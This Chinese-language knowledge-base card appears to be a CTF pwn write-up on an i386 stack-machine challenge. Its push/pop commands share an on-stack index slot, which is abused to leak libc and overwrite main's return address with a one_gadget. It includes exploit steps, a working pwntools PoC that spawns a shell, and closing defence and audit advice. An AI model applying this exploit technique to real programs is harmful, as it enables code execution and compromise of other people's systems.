---
id: binary-pwn-stack-vm-push-pop-index-base-leak-onegadget-overwrite
title: 自定义栈机的 pop/push 共用栈上索引槽：push(93) 把索引基准推到 main 保存的返回地址槽，pop 泄 __libc_start_main+247，push(one_gadget) 再覆盖回去
type: scenario
domain: binary
path: binary/pwn/stack
technique: stack-machine-push-pop-index-slot-leak-onegadget-overwrite
tags:
- pwn
- stack
- i386
- pie
- full-relro
- stack-machine
- arbitrary-read-write
- libc-leak
- onegadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:11+08:00'
  notes: 已对照原文与截图核对：pop/push 共用栈上索引槽 0xfffc7548(初值-1)、push(93) 基准推进(0xfffc76bc-0xfffc7548=0x174/4=93)、pop 泄 __libc_start_main+247、push(one_gadget) 覆盖 main 返回地址；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-vm-push-pop-index-base-leak-onegadget-overwrite/
draft: false
kb_aliases:
- 虚拟栈 pop push 索引槽
- push(93) 改索引基准
- 栈机任意读写返回地址
- pop 泄 libc push 写 one_gadget
- stack machine push pop index on stack
---

## 一句话结论

一个把「push/pop」做成命令的模拟栈程序，其 pop/push 用的下标以指针的形式放在栈上（gdb 观察 0xfffc7548 处 dword，初值 −1），且 `push(n)` 会把索引值改成 n 并写槽。于是 `pop(); push(93); pop()` 就读出「索引槽 + 93×4」处的值——正好是 main 保存的返回地址 `__libc_start_main+247`（0xfffc76bc − 0xfffc7548 = 0x174 = 93×4）；算得 libc 基址和 one_gadget 后，再 `push(one_gadget)` 把同一槽（main 返回地址）改掉，发 `x` 正常退出 main 即跳 one_gadget 拿 shell。

## 原理

- **模拟栈机的状态**：程序提供 `p`（pop）、`i N`（push N）、`x`（exit）等命令；pop/push 不是普通数组访问，而是经 PIE 的 PC 相对寻址算出一个栈上指针 `a1`，再按 `*a1` 当下标读写：反编译近似 `stack_pop(p){ *p += delta; return p[*p]; }`、`stack_push(p, v){ r=*p; *p += delta2; p[r+1]=v; }`（实际汇编见 `lea edx, (unk_1FBF - 1FC0h)[eax]`、`mov [edx+eax*4+4], ecx`）。
- **索引槽在栈上**：gdb 在 pop/push 入口单步可见，二者用的下标都来自同一个栈地址 `0xfffc7548`（初始值 −1）：pop 时 `【eax-1】` 就是下标，随后被写回；push 时 `ecx` 是 (下标+1) 且 `[edx+eax*4+4]` 正好也算到 `0xfffc7548`。也就是说「索引变量」和「虚拟栈数据」在同一片栈内存里，索引本身可被参数改变。
- **push 改变基准**：`pop()` 一次后 `push(93)`，索引被设成 93（0xfffc7548 起算的第 93 个 dword）；此后 `pop` 读的就是 `0xfffc7548 + 93*4` 处。原文在 main 的 `retn` 处下断：返回地址在 0xfffc76bc，`0xfffc76bc − 0xfffc7548 = 0x174`，`0x174 / 4 = 0x5d = 93`。
- **泄 libc**：该处的值是 `__libc_start_main+247`（libc 里固定的返回点）；于是 `libc_base = leak − libc.symbols['__libc_start_main'] − 247`，再算 `one_gadget = libc_base + offset`（不同 libc 版本 offset 不同，须用题目给的 libc 核对）。
- **写返回地址**：`push` 与 `pop` 共用同一个索引槽：在同一个基准下再 `push(one_gadget)` 就把 one_gadget 写到刚才读出的那个 dword（main 的返回地址）上；随后发 `x` 退出 main → `ret` 到 one_gadget。
- **为什么能成功**：该程序保护为 Full RELRO + Canary + NX + PIE，常规 GOT 写/栈溢出不可行；但「索引槽自身在栈上且被 push 的数值改写」这个设计缺陷让 pop/push 变成相对栈的任意读/写原语（基准就是栈上地址），绕过 PIE（不需要知道 PIE 基址，因为地址是「栈上索引槽 + n×4」的相对偏移）。

## 触发条件

- 程序提供用户可控的「栈/数组索引 + 读写」命令（或 push/pop 这种用索引变量做偏移的模拟栈），且索引变量不校验范围/不为每次操作重置。
- push 的参数能落到「索引变量」所在位置（或共享同一槽），使后续 pop/push 的基准变成任意 n。
- 索引槽与某返回地址的差值能用 gdb 量出来（本实例 0x174，对应 n=93），且 n 能作为 push 参数传入。
- 有 libc 泄露需求（PIE/ASLR 开）且能拿到对应 libc 算 one_gadget；或可写/读其他栈目标（canary、saved rbp、其它返回地址）。
- 程序在索引改变后仍能正常执行一次 pop 与一次 push 并走到退出路径。

## 利用步骤

1. gdb 在 main 的 `retn` 处下断，看 main 将退出时的栈布局：记下保存返回地址（`__libc_start_main+247`）地址与索引槽（0xfffc7548）地址。
2. 算差：`(ret_slot − idx_slot) / 4 = n`（实例 0x174/4 = 0x5d = 93）。
3. 交互：`pop()`（第一次，让索引槽进入可用状态）；`push(93)`（把基准推到 93）；`pop()` 读出 `__libc_start_main+247`。
4. `libc_base = leak − __libc_start_main − 247`，算 `one_gadget`（对题目 libc 做 one_gadget 或已知偏移）。
5. `push(one_gadget)`（用能塞进 32 位的写法，如负数 `one − 2^32`）把同一槽（main 返回地址）写成 one_gadget。
6. 发 `x` 退出 main → 返回地址跳到 one_gadget → getshell。

## PoC

```python
from pwn import *
p = process('./chall')            # 原题远程地址略
libc = ELF('./libc-2.23.so.i386')

def push(num):
    p.recvuntil(b"Cmd >>\n"); p.sendline(b"i " + str(num).encode())

def pop():
    p.recvuntil(b"Cmd >>\n"); p.sendline(b"p")
    p.recvuntil(b"Pop -> ")
    return int(p.recvline()) & 0xffffffff

pop()                                   # 第一次 pop 准备索引
push(93)                                # 0xfffc76bc - 0xfffc7548 = 0x174; 0x174/4 = 0x5d = 93
libc_base = pop() - libc.symbols['__libc_start_main'] - 247
one = libc_base + 0x5fbc5               # one_gadget offset 依 libc 版本/远程环境自行核对
push(one - (1 << 32))                   # 负整数形式把 one_gadget 写回同一返回地址槽
p.recvuntil(b"Cmd >>\n"); p.sendline(b"x")
p.interactive()
```

说明：`push(93)` 的 `93` 与 `0x5fbc5` 是原题这份 libc 的实测值；不同环境 libc/one_gadget 偏移不同。原 exp 里 pop/push 的输入协议按菜单 `Cmd >>`、`Pop -> ` 解析；`x` 触发退出。

## 变体与关联

- **索引型任意读写**：同类技巧还见于「索引型任意地址读写打全保护 PIE：读 main 栈帧泄 libc/PIE 基址，改写返回地址重入 main 后任意写 ROP」（[[binary-pwn-stack-index-arbitrary-rw-main-frame-leak-ret2main-rop]]）。
- **任意写返回地址的其它形式**：栈溢出后 ret2libc/one_gadget（[[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]）；本卡没有溢出，靠的是「索引槽在栈上」这一逻辑缺陷。
- **变体**：如果 push 只能向上越界，则可选能到达的 canary/返回地址/saved rbp 槽；如果索引槽在 .bss，则变成任意地址读写（更接近 GOT 打法）。
- **边界**：索引槽与返回地址差不是 4 的整数倍、或 push 参数限制为正数/范围，可能打不到返回地址；开了 full RELRO 不影响本卡（打的是栈上返回地址，不是 GOT）。

## 检测与防御

- **代码**：pop/push 的索引必须是局部变量并做上下界检查（`0 <= idx <容量`），每次操作重新初始化；索引变量不要与栈数据区重叠，也不要让 push 的数值能写回索引。
- **编译器/构建**：栈保护（Canary）、PIE、Full RELRO 能抬高但挡不住「索引槽在栈上」这类逻辑缺陷；仍需代码级边界校验。
- **审计**：搜索 `a1[index] = value`、`return a1[*p]` 类将用户输入当索引的模式，特别注意用函数参数传入的指针/含 `-1` 初值的情况；运行期监控 `Cmd >>` 交互里异常的负数/大数 push。
